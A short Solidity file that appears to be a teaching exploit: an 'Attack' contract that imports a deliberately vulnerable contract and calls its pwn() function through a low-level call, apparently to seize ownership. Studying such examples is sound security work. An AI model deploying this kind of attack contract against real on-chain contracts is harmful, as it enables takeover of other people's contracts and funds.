// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "./Vulnerable1.sol";

contract Attack {
    address public hackMe;

    constructor(address _hackMe) {
        hackMe = _hackMe;
    }

    function attack() public {
        hackMe.call(abi.encodeWithSignature("pwn()"));
    }
}
